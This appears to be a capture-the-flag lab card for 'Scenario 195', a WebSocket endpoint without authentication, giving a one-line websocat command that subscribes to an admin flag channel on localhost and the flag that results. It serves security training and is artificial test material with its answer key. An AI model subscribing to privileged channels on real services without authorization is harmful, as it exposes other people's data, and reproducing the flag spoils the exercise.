# Scenario 195 — WebSocket without authentication

**Port:** 8195 · **Difficulty:** easy · **Mode:** black-box · **Vuln:** WS-NOAUTH

```bash
websocat ws://localhost:8195/ws <<< 'subscribe admin:flag'
```

## Flag
`FLAG{59e79218ea47a68ddc22ddd38b16c088}`
